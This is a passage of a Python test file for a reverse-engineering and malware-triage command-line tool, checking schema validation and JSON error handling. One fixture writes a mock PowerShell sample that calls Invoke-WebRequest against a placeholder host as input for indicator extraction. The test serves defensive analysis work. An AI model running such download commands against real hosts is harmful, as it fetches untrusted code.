    manifest_file = Path(auto_res["manifest_path"])
    with manifest_lock(manifest_file):
        save_manifest(manifest_file, manifest)
    assert manifest_file.is_file()


def test_h6_h27_m14_summary_diff_schema_and_cli_json_error_contract(tmp_path: Path, capsys: pytest.CaptureFixture[str]):
    # H6: diff_static_summaries rejects unknown export_schema
    with pytest.raises(ValueError, match="export schema"):
        diff_static_summaries({"export_schema": "reverselab-ghidra-summary-v99"}, {"functions": []})

    # H27: inspect --json error contract emits valid JSON on stdout with non-zero exit
    rc = cli_main(["inspect", str(tmp_path / "missing.bin"), "--json"])
    out = capsys.readouterr().out
    assert rc == 2
    assert "error" in json.loads(out)

    # H27: ioc -o refusing to overwrite input sample
    sample = tmp_path / "in.ps1"
    sample.write_text('Invoke-WebRequest "https://cli.example.invalid/a"', encoding="utf-8")
    rc2 = cli_main(["ioc", str(sample), "-o", str(sample), "--json"])
    out2 = capsys.readouterr().out
    assert rc2 == 2
    assert "overwrite input" in json.loads(out2)["error"].lower()

    # M14: case --create with invalid claim args does NOT leave empty manifest on disk
    case_rc = cli_main(
        [
            "case",
            "should-not-exist",
            "--root",
            str(tmp_path),
            "--create",
            "--add-claim",
            "--text",
            "bad",
            "--status",
            "confirmed",
            "--json",
        ]
    )
    capsys.readouterr()
    assert case_rc == 2
    assert not (tmp_path / "cases" / "should-not-exist" / "ai_manifest.json").exists()
